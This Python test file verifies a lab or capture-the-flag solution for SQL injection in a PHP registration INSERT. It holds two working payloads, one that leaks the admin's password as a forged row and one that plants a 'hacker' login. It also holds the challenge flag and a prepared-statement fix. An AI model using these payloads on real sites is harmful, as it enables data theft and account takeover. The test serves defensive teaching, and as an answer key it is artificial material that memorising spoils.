"""Prove the documented solution (solution.md): the payloads break out of the
INSERT and reach their goals, the documented fix stops them, and normal use
still works after it.

Spoilers: the payloads, the flag and the fix are exactly the ones documented
in solution.md.
"""
import unittest

from container import engine
from solution import Solution


# solution.md, "The fix": a prepared statement instead of interpolation, with
# the try/catch of the shipped code so a failed INSERT shows the app's banner.
FIX = """<?php
$stmt = $db->prepare("INSERT INTO `users` (username, password) VALUES (?, ?)");
$stmt->bind_param("ss", $regUser, $regPassHash);
try {
  $insertOk = $stmt->execute();
} catch(Exception $e) {
  $insertOk = false;
}
?>
"""

# solution.md, "Walkthrough", c: a second row whose username is the admin's secret.
SUBQUERY = "(SELECT password FROM users WHERE uid=1)"
EXFIL = f"pwn', 'x'),({SUBQUERY}, 'y') -- "
# The admin's own row holds the flag as its password, only the forged one as its username.
FORGED_ROW = "<td>N0tAHa5Hbu1y0urFLA9</td><td>y</td>"


class SqliInsertSolution(Solution, unittest.TestCase):
    def register(self, username, password="whatever"):
        """Register on a clean table (the documented Reset button), and list the users."""
        self.page("?action=reset")
        form = {"reg_username": username, "reg_password": password, "register_submit": "Register"}
        return self.page("", form, level=2)

    def login(self, username, password):
        return self.page("", {"username": username, "password": password, "login_submit": "Login"})

    def test_documented_solution(self):
        # solution.md, "Walkthrough", d: a row with a hash of a password we know.
        known = engine("exec", self.container, "php", "-r",
                       'echo password_hash("letmein", PASSWORD_DEFAULT);')
        backdoor = f"hacker', '{known}') -- "

        with self.subTest("the documented attack reaches its documented goal"):
            text = self.register(EXFIL)
            self.assertIn("Registration successful", text)
            self.assertIn(FORGED_ROW, text)
            self.register(backdoor)
            self.assertIn("Welcome, hacker!", self.login("hacker", "letmein"))
        with self.subTest("the documented fix stops the same attack"):
            self.save_fix(FIX)
            with self.subTest(payload="exfiltration"):
                self.until(lambda: FORGED_ROW not in self.register(EXFIL),
                           "the fix does not stop the exfiltration payload")
                self.assertIn(SUBQUERY, self.register(EXFIL))   # stored as plain text
            with self.subTest(payload="backdoor"):
                def stopped():
                    self.register(backdoor)
                    return "Invalid username or password." in self.login("hacker", "letmein")
                self.until(stopped, "the fix does not stop the backdoor payload")
        with self.subTest("normal use still works after the fix"):
            self.assertIn("Registration successful", self.register("bob", "secret"))
            self.page("", {"logout": "1"})
            self.assertIn("Welcome, bob!", self.login("bob", "secret"))
